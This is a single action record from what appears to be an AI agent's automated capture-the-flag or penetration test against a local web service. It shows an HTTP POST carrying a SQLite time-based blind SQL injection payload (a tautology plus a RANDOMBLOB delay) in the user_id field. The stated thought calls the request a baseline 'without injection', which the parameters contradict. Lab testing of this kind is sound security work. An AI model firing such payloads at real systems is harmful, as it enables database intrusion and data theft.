# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 发送无注入的heavy query基线请求，对比响应时间确认RANDOMBLOB延迟是否可区分

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~15s, 若响应时间显著低于注入请求则确认时间盲注信道可用","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=test\u0026user_id=10032' OR '1'='1'; SELECT CASE WHEN (SELECT COUNT(*) FROM sqlite_master) \u003e 0 THEN LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(50000000)))) ELSE 1 END--\u0026password=knownpass123","redirect-times":0,"regexp-match":"(flag\\{|error|SQL|syntax)","show-request":"yes","timeout":20,"url":"http://127.0.0.1:32804/password/test"},"human_readable_thought":"发送无注入的heavy query基线请求，对比响应时间确认RANDOMBLOB延迟是否可区分","identifier":"sqli_time_blind_baseline_heavy","next_movements":[{"id":"verify_known_password_write","op":"done"}]}
```

